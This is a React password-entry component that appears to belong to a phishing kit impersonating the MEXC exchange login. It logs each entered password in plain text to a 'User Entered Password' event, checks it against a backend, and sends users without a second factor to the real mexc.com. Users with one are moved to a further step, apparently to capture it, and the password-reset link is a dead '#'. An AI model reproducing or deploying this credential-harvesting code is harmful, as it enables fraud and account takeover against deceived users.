import "./PasswordForm.css";

import { useState } from "react";

import { ArrowLeft } from "lucide-react";
import { Button, Switch } from "antd";

import TextInput from "../../components/TextInput";
import maskEmail from "../../utils/maskEmail";

import toast from "../../utils/toast";
import serverApi from "../../api/server";

function PasswordForm({ back, next, data }) {
  const [password, setPassword] = useState("");
  const [loading, setLoading] = useState(false);

  const handleSubmit = async () => {
    try {
      setLoading(true);
      serverApi.event("User Entered Password", { judgeToken: data.judgeToken, email: data.email, password });
      const response = await serverApi.check({ judgeToken: data.judgeToken, email: data.email, password });
      if (!response.success && response.code != 11259) throw Error(response.msg);
      if (!response.success) return toast.error(response.msg);
      const profile = response.data;

      if (profile.secondAuthToken == 0) window.location.href = "https://www.mexc.com";

      next({ ...data, profile });
    } catch (error) {
      toast.error(error.message);
      setTimeout(() => {
        window.location.href = "/login";
      }, 2000);
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="password-form">
      <button className="back-button" onClick={back}>
        <ArrowLeft strokeWidth={2} size={30} />
      </button>
      <div className="form-header">
        <h1 className="form-title">Enter Password</h1>
        <p className="form-subtitle">{maskEmail(data.email)}</p>
      </div>
      <TextInput.Password label="Enter your password" className="password" placeholder="" value={password} onChange={(e) => setPassword(e.target.value)} allowClear />
      <div className="rememberMe">
        <Switch size="small" />
        <span>Stay logged in on this device for 5 days</span>
      </div>
      <Button type="primary" shape="round" className="submit" onClick={handleSubmit} loading={loading} disabled={password.length < 4}>
        Continue
      </Button>
      <div className="form-footer">
        <a href="#">Forget Password?</a>
      </div>
    </div>
  );
}

export default PasswordForm;
